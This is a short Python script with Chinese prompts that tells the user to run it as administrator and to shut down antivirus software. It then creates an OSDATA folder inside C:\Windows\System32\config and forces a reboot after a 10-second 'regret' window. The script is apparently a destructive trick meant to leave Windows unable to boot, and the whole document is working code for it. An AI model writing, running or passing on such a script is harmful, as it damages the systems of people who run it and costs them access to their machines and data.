import os
import time
input("请确认使用windows管理员权限运行\n------并关闭所有杀毒软件------")
try:
    os.mkdir('C:\Windows\System32\config\OSDATA')
except:
    print("错误,权限不足")
else:
    print("已成功创建OSDATA文件夹,你有10s的时间反悔")
    time.sleep(10)
    os.system("shutdown /r /t 1")